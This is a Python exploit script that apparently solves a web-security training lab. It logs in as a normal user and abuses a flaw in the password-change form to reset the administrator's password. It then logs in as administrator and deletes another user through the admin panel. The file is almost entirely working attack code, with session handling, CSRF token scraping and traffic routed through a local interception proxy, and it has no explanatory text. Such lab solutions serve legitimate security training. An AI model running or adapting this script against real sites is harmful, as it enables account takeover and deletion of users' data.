import requests
import sys
import urllib3
import urllib
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def get_csrf_token(s,url):
	r=s.get(url+'/login',verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find("input")['value']
	return csrf

def business_logic_flaw(s,url):
	csrf=get_csrf_token(s,url)
	data={'csrf':csrf,'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		csrf=get_csrf_token(s,url)
		data={'csrf':csrf,'username':'administrator','new-password-1':'password','new-password-2':'password'}
		r=s.post(url+'/my-account/change-password',data=data,verify=False,proxies=proxies)
		response=s.get(url+'/logout',verify=False,proxies=proxies)
		if "200" in str(response.status_code):
			csrf=get_csrf_token(s,url)
			data={'csrf':csrf,'username':'administrator','password':'password'}
			r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
			r=s.get(url+'/admin/delete?username=carlos',verify=False,proxies=proxies)
			response=s.get(url+'/admin',verify=False,proxies=proxies)
			if "carlos" not in response.text:
				print("[+] Successfully deleted user Carlos")
			else:
				print("[-] Not successful exploit")
		else:
			print("[-] Logout not successful")
	else:
		print("[-] Failed login was not successful")
		sys.exit(-1)

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	business_logic_flaw(s,url)

